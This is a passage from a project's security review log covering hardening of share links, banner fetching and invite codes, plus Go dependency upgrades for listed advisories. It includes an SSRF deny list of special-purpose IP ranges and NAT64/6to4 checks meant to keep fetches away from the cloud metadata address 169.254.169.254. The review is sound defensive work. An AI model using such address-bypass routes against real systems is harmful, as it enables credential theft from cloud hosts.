context, so one client hanging up can no longer leave an artless card cached
for everyone.

**Hardening from the same review — LOW:**

- **`join.code` skipped the admin-credential guard** that `join.password`
  has. A spec could name `AdminPassword` as an invite code and a link with the
  address switch on would show it. Only `spec.manage` holders write specs, so
  this was a guard gap rather than an escalation; `validateJoin` now applies
  `adminLike` and the query-password check to the code too.
- **Banner address checks** missed some special-purpose ranges. `PublicAddr`
  now also refuses `0.0.0.0/8`, `192.0.0.0/24`, `198.18.0.0/15`,
  `240.0.0.0/4`, Teredo `2001::/32`, local-use NAT64 `64:ff9b:1::/48` and
  `fec0::/10`, and judges NAT64 (`64:ff9b::/96`) and 6to4 (`2002::/16`)
  addresses by the IPv4 address inside them, so a NAT64 gateway cannot reach
  `169.254.169.254`. The URL is admin-set and TLS verification already
  required a valid certificate, so exposure was low.
- **Banner memory bounds.** The decode cap drops from 8192×4096 to 4096×2048
  (a 16-bit image at the cap decodes into about 64 MB). Cached art is now
  bounded in height as well as width, and is always stored as 8-bit RGBA, so a
  tall or 16-bit banner can no longer be cached at full decoded size.
- **`card.png` is `Cache-Control: private`**, not `public`, so a CDN in front
  of the Panel (Cloudflare caches `.png` by default) cannot keep serving a
  revoked link's card, join values included, for the 60 s it was allowed.

**Dependencies:**

- **Go toolchain 1.26.6 → 1.26.11.** `govulncheck` reported 14 called
  standard-library advisories, all fixed in 1.26.9–1.26.11: `net/http` (HTTP/2
  trailer memory exhaustion, HPACK encoder race, flow-control refunds,
  CONNECT desync, Range header size, MaxBytesReader race), `html/template`
  (two context-tracking fixes), `crypto/tls` (ECH outer extensions),
  `crypto/x509` (distrusted intermediates), `net/textproto`/`mime/multipart`
  (memory limit bypass). Release binaries pick the toolchain up through
  `go-version-file: go.mod`; the Docker images build on `golang:1.26-alpine`.
- **OpenTelemetry 1.45.0 → 1.47.0** (Dependabot alerts #54, #55,
  GHSA-q7gw-24fr-5p69: attribute-length limit bypass). Indirect, via the
  Docker SDK; not called.
- **`golang.org/x/net` 0.59.0 → 0.62.0** (GO-2026-6860/6866, `html`
  rendering; not called) and **`golang.org/x/crypto` → 0.59.0**.

### Checked and found safe

Share links: 256-bit tokens stored as SHA-256 and looked up by digest; one
identical `no-store` 404 for unknown, revoked, expired and deleted-server
links; the token never reaches logs or audit; `Referrer-Policy: no-referrer`;
every page field escaped by `html/template` (including `og:` content and
`data-copy`), `share.js` writes only `textContent`; revoke filtered by
`server_id` in both stores; the card is an allowlist; banner fetch checks the
address in the dialer after DNS, with `Proxy: nil`, three https-only
redirects, 4 s and 12 MB. Mail: `html/template` for HTML parts, header values
refuse CR/LF and subjects are Q-encoded. Web: the one `{@html}` (spec
highlighter) escapes before wrapping. `npm audit` (prod + dev): 0. `go vet`,
`staticcheck`: clean. `gosec`: no finding outside the triaged baseline; the
new G705 on `card.png` is a PNG under `nosniff`.

### Accepted with monitoring (no upstream fix)

Unchanged: `GO-2026-4883`, `GO-2026-4887` (Docker SDK, called, `Fixed in:
N/A`), `GO-2026-5051` (go-smb2 client, operator-configured share), plus the
uncalled Docker SDK `GO-2026-5617`, `GO-2026-5668`, `GO-2026-5746`.

### Residual, by design

A link with the password switch on shows the **current** password, so
changing the password does not shut out someone holding the link; revoke it
too. The wiki's share-links page says to change the password when revoking;
it now also says to revoke when changing.

## Dependency sweep + Docker SDK migration (2026-12-17)

Pass on `main` at 0.71.1: GitHub security alerts, `govulncheck`, `npm audit`.

### Fixed this pass

- **`GO-2026-7077`** — data race in `github.com/pkg/sftp` that lets a client
  crash the server with pipelined OPEN and READ/WRITE requests. Reachable: the
  Agent's SFTP server. **Fix:** v1.13.10 → v1.13.13 (#487).
- **`GO-2026-7052`, `GO-2026-7051`, `GO-2026-7049`, `GO-2026-7039`,
  `GO-2026-7037`** — CPU and memory exhaustion in `net/http` and
  `mime/multipart`, reachable from the Panel's HTTP server and the file-upload
  handler. **Fix:** toolchain go1.26.11 → go1.26.12, `golang.org/x/net`
  v0.62.0 → v0.65.0 (#487).
- **`GO-2026-6824`** — `go-chi/chi` v5.4.0 → v5.5.0. Imported, not called (#487).

### Docker SDK advisories retired

The Agent moved from `github.com/docker/docker` (v28.5.2, the last release of
that module path) to `github.com/moby/moby/client` and
`github.com/moby/moby/api` (#489). Advisories filed against the old path could
never be fixed there, so they were accepted pass after pass. With the old
module out of the build, `govulncheck` no longer reports any of them:
`GO-2026-4883`, `GO-2026-4887`, `GO-2026-5617`, `GO-2026-5668`, `GO-2026-5746`,
and the new `GO-2026-7067` (Dependabot alert 56, Swarm overlay frame
injection). None was ever on a Kraken call path; all are daemon-side.

Every SDK call now goes through one adapter, `internal/agent/dockerclient.go`.

### Accepted with monitoring (no upstream fix)

`govulncheck` reports one advisory: **`GO-2026-5051`** (go-smb2 client,
operator-configured share), unchanged.

`npm audit` (web): 0 vulnerabilities.
